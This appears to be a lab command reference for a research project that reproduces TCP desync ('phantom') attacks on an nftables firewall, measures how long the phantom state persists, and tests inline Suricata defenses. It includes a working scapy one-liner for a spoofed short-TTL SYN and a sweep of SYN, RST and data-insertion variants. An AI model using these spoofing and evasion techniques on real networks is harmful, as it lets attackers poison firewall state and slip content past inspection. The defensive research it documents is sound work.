# Baseline lab - setup, attack, defense & verification commands

Status: **nftables baseline confirmed** - SYN + RST desync on IPv4 and IPv6 (TTL/hop-limit 3), data
insertion packet-level only, two identical 72-case sweeps. Persistence measured. **Suricata inline
reassembly defense confirmed** - drops the data-insertion that plain nftables passes. Research
narrative/topology/findings are in `README.md`; this file is the command reference for rebuilding node
state after a restart and re-running the experiments.

The lab uses 7 `phantom-node` Docker nodes (see `Dockerfile`). Nodes lose all IP/route/firewall config
on every Stop (no persistent network daemon), so after a restart re-run `phantom-config.sh` then
`phantom-roles.sh`. All scripts assume they run **on the GNS3 VM** (`ssh gns3@<VM-IP>`); they are kept
on the VM at `/opt/gns3/` and copied here for the repo.

---

## Addressing plan

Path: **Client -> R1 -> FW -> R2 -> Server** = 3 routed hops. AttackerC hangs off R1, AttackerS off R2.
Point-to-point links are `/30` (IPv4) and `/64` (IPv6).

| Segment | IPv4 | IPv6 |
|---|---|---|
| Client <-> R1 | `10.0.1.0/30` (Client `.1`, R1 `.2`) | `fd00:1::/64` |
| R1 <-> FW | `10.0.2.0/30` (R1 `.1`, FW `.2`) | `fd00:2::/64` |
| FW <-> R2 | `10.0.3.0/30` (FW `.1`, R2 `.2`) | `fd00:3::/64` |
| R2 <-> Server | `10.0.4.0/30` (R2 `.1`, Server `.2`) | `fd00:4::/64` |
| AttackerC <-> R1 | `10.0.5.0/30` (AttackerC `.1`, R1 `.2`) | `fd00:5::/64` |
| AttackerS <-> R2 | `10.0.6.0/30` (AttackerS `.1`, R2 `.2`) | `fd00:6::/64` |

Interface map (per `phantom-config.sh`): R1 `eth0`=Client, `eth1`=FW, `eth2`=AttackerC; FW `eth0`=R1,
`eth1`=R2; R2 `eth0`=FW, `eth1`=Server, `eth2`=AttackerS; Server uses `eth1` (not eth0).

---

## 1. Build the image & topology (one time)
```bash
# On the GNS3 VM, build the phantom-node image, then register it in GNS3 as a
# Docker template (Edit > Preferences > Docker containers), adapters = 4, console = telnet.
docker build -t phantom-node:latest .
```
Open `phantom-lab.gns3` in GNS3 (7 nodes, FW in the middle), press the green play, wait for all green.

## 2. Bring the lab up after any restart
```bash
sh /opt/gns3/phantom-config.sh    # addresses + routes + rp_filter=0 on routers + dual-stack web server
sh /opt/gns3/phantom-roles.sh     # the nftables firewall ruleset on FW
# phantom-config.sh ends with a Client->Server ping test (v4 + v6); expect 0% loss both.
```
`phantom-config.sh` sets every node's addresses/routes, enables `ip_forward` + `ipv6 forwarding` and
`rp_filter=0` on R1/R2/FW, and starts a dual-stack HTTP server on the Server. `phantom-roles.sh`
installs the FW's nftables ruleset: `policy drop`; drop `ct state invalid`; accept
`established,related`; accept new TCP/80 to the Server (v4 + v6); accept ICMP/ICMPv6 echo + NDP; log
and drop the rest.

## 3. Verify
```bash
sh /opt/gns3/phantom-verify.sh    # quick Step-7/8 style check
sh /opt/gns3/phantom-fulltest.sh  # full v4+v6 connectivity + firewall + one desync, writes a report
```

---

## 4. Attack - the desync sweep
```bash
# Full matrix (SYN/RST/data x AttackerC/AttackerS/both x IPv4/IPv6 x TTL 2,3,4):
python3 /opt/gns3/phantom-sweep.py
# Narrow while testing, e.g. just the proven SYN baseline, AttackerC, IPv4:
python3 /opt/gns3/phantom-sweep.py --variants syn --sources ac --protos v4 --ttls 3
```
The sweep fires each crafted packet, captures on the FW egress and on the endpoint, and writes one
CSV row per case plus pcaps to `~/phantom-results/<timestamp>/`. Verdict: **DESYNC** = the packet was
seen leaving the FW but not seen at the endpoint. Expected pattern per case: TTL 2 `stopped-at-FW`,
TTL 3 `DESYNC`, TTL 4 `reached`. (Committed run: `results/baseline-sweep.csv` + `-run2.csv`.)

Manual single-shot desync (what the sweep automates), spoofing the client's source so the firewall
attributes the phantom to the real Client:
```bash
AC=$(docker ps --format '{{.Names}}' | grep -m1 'GNS3\.AttackerC\.')
FW=$(docker ps --format '{{.Names}}' | grep -m1 'GNS3\.FW\.')
SRV=$(docker ps --format '{{.Names}}' | grep -m1 'GNS3\.Server\.')
# IPv4 TTL=3 SYN spoofed as the Client:
docker exec "$AC" python3 -c "from scapy.all import *; send(IP(src='10.0.1.1',dst='10.0.4.2',ttl=3)/TCP(sport=40001,dport=80,flags='S'))"
docker exec "$FW"  conntrack -L -p tcp --dport 80   # -> SYN_SENT src=10.0.1.1 ... [UNREPLIED]
docker exec "$SRV" conntrack -L -p tcp --dport 80   # -> 0 flow entries (server never saw it)
# IPv6 hop-limit=3 is identical with IPv6(src='fd00:1::1',dst='fd00:4::2',hlim=3).
```
**Negative control:** same command with `ttl=64` -> the packet reaches the Server (`reached`), no
desync. This is also TTL 4 = `reached` in the sweep.

---

## 5. Persistence - how long the phantom lives
```bash
# Half-open (SYN phantom): fire the TTL=3 SYN above, then watch the FW conntrack entry count down:
docker exec "$FW" sh -c 'while conntrack -L -p tcp --dport 80 2>/dev/null | grep -q 40001; do \
  conntrack -L -p tcp --dport 80 | grep 40001; sleep 15; done; echo GONE'
# -> SYN_SENT counts 119 -> 0 and disappears at ~120s.

# The configured idle timeouts (read them straight off the FW):
docker exec "$FW" cat /proc/sys/net/netfilter/nf_conntrack_tcp_timeout_syn_sent     # 120   (half-open)
docker exec "$FW" cat /proc/sys/net/netfilter/nf_conntrack_tcp_timeout_established  # 432000 (= 5 days)
```
Phantom lifetime = the firewall's idle timeout for the state it is in (~120 s half-open, 5 days
established), and an attacker can refresh it to extend that.

---

## 6. Defense - inline Suricata (reassembly) via nsenter + NFQUEUE

Suricata runs as a **host** process inside the FW node's network namespace (sidesteps the
Debian-container / Ubuntu-host package mismatch). Rules: `defense/phantom.rules`.

```bash
# One time, on the Ubuntu GNS3 VM host:
sudo apt-get update && sudo apt-get install -y suricata && suricata -V   # 8.0.3

# Inline (IPS, drop): start Suricata on NFQUEUE 0 FIRST, THEN add the queue rule (bypass = no blackhole)
sh /opt/gns3/phantom-ids-inline.sh      # defense/phantom-ids-inline.sh
#   internally: FW_PID=$(docker inspect -f '{{.State.Pid}}' <FW>)
#   sudo setsid nsenter -t $FW_PID -n suricata -q 0 --runmode workers -c /etc/suricata/suricata.yaml -S phantom.rules -l /tmp/suri-log
#   sudo nsenter -t $FW_PID -n nft insert rule inet filter forward queue num 0 bypass

# Re-run the data-insertion with Suricata inline and read its catch:
sh /opt/gns3/phantom-ids-after2.sh      # defense/phantom-ids-after.sh
#   -> fast.log: [Drop] [1:1000001] PHANTOM-INSERT short-TTL data insertion {TCP} 10.0.1.1:41001 -> 10.0.4.2:80
#   -> legit HTTP control still returns 200

# BETTER (honest, non-circular) defense: TTL-floor rule instead of the planted marker.
# TTL <= 3 (written ttl:<4, Suricata has no <=) drops the short-TTL desync packet (arrives at FW at
# TTL 2) but not legit traffic (~TTL 63). Run alone, this rule stops the attack by itself.
sh /opt/gns3/phantom-ids-ttl.sh         # defense/phantom-ids-ttl.sh
#   rule:  drop ip any any -> any any (msg:"short-TTL desync packet dropped (ttl<=3 at FW)"; ttl:<4; sid:1000003; rev:2;)
#   -> fast.log: [Drop] [1:1000003] short-TTL desync packet dropped (ttl<=3 at FW) {TCP} 10.0.1.1:41001 -> 10.0.4.2:80
#   -> legit HTTP control still 200. Measured: attack TTL=2 at FW, legit TTL=63.

# Insertion/evasion demo (Suricata in ALERT mode: it SEES content the server never gets):
sh /opt/gns3/phantom-ids-evasion.sh     # defense/phantom-ids-evasion.sh

# Cleanup -> remove the queue rule FIRST, then stop Suricata; FW returns to clean baseline:
sh /opt/gns3/phantom-ids-cleanup.sh     # defense/phantom-ids-cleanup.sh
docker exec "$FW" nft list ruleset | grep -c queue   # -> 0
```

### Defense results (see `results/suricata/`)
- `suricata-fast.log` - the `[Drop]` of the inserted segment (IPS mode).
- `part2-alert-fast.log` - 3 alerts in ALERT mode (IDS reassembled content the server never received).
- `suricata-alerts.eve.json` - EVE record, `action: blocked`.
- `RESULTS.md` - full before/after write-up + how to reproduce.

**Finding:** plain nftables passes the short-TTL data-insertion (it tracks connection state, not
stream content); an inline reassembling IDS (Suricata) detects and drops it, and is itself desyncable
by it in alert mode. Stream reassembly is the pivot - the Linux-side counterpart to pfSense's
`scrub reassemble tcp`.
